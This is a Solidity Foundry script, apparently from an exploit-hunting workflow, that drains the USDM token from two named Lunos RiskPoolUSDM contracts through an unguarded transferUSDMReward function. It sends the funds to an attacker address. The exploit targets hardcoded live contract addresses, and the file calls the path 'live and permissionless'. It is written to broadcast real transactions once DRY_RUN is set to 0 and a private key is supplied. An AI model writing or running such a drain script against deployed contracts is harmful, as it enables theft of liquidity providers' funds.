// SPDX-License-Identifier: MIT
pragma solidity ^0.8.23;

/// Minimal cheatcode interface (no forge-std dependency vendored).
interface Vm {
    function startBroadcast(uint256 privateKey) external;
    function startBroadcast(address signer) external;
    function stopBroadcast() external;
    function envUint(string calldata name) external view returns (uint256);
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, address defaultValue) external view returns (address);
    function addr(uint256 privateKey) external view returns (address);
    function deal(address who, uint256 newBalance) external;
}

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);
}

interface IRiskPoolUSDM {
    function currency() external view returns (address);
    function MIN_LP_CAPITAL() external view returns (uint256);
    function transferUSDMReward(address _to, uint256 _amount) external;
}

/// EX-49 — Lunos RiskPoolUSDM unguarded transferUSDMReward drain.
/// NO-GO economics (dust ~$0.03 net after full ETH exit), but path is live and
/// permissionless. Runs DRY_RUN=1 by default (no broadcast) unless DRY_RUN=0.
/// Env: PRIVATE_KEY (broadcast only), ATTACKER_ADDRESS (or derived from key),
///      DRY_RUN (default 1).
contract EX49Drain {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant USDM = 0x59D9356E565Ab3A36dD77763Fc0d87fEaf85508C;
    address constant RP0 = 0xe777FF5F62a552F41200c1b61B8811cE7d64Bfc5;
    address constant RP1 = 0xf132F417CE26e2192B6B6295E6c88395e8bF81Af;

    event PlannedDrain(address indexed pool, address indexed to, uint256 amount);

    function run() external {
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address to = vm.envOr("ATTACKER_ADDRESS", address(0));

        if (to == address(0) && pk != 0) {
            to = vm.addr(pk);
        }
        require(to != address(0), "ATTACKER_ADDRESS or PRIVATE_KEY required");
        require(IRiskPoolUSDM(RP0).currency() == USDM, "RP0 currency mismatch");
        require(IRiskPoolUSDM(RP1).currency() == USDM, "RP1 currency mismatch");

        uint256 bal0 = IERC20(USDM).balanceOf(RP0);
        uint256 min0 = IRiskPoolUSDM(RP0).MIN_LP_CAPITAL();
        uint256 bal1 = IERC20(USDM).balanceOf(RP1);
        uint256 min1 = IRiskPoolUSDM(RP1).MIN_LP_CAPITAL();
        uint256 amt0 = bal0 > min0 ? bal0 - min0 : 0;
        uint256 amt1 = bal1 > min1 ? bal1 - min1 : 0;

        require(amt0 > 0 || amt1 > 0, "nothing drainable above MIN_LP_CAPITAL");
        emit PlannedDrain(RP0, to, amt0);
        emit PlannedDrain(RP1, to, amt1);

        uint256 beforeBal = IERC20(USDM).balanceOf(to);

        if (dryRun) {
            require(pk == 0, "DRY_RUN=1: do not supply PRIVATE_KEY for dry run");
            // Local fork simulation only; deal gas for the simulated sender.
            vm.deal(to, 1 ether);
            vm.startBroadcast(to);
        } else {
            require(pk != 0, "PRIVATE_KEY required for broadcast");
            vm.startBroadcast(pk);
        }

        if (amt0 > 0) {
            IRiskPoolUSDM(RP0).transferUSDMReward(to, amt0);
        }
        if (amt1 > 0) {
            IRiskPoolUSDM(RP1).transferUSDMReward(to, amt1);
        }

        vm.stopBroadcast();

        uint256 gained = IERC20(USDM).balanceOf(to) - beforeBal;
        require(gained > 0, "simulation produced no USDM gain");
    }
}
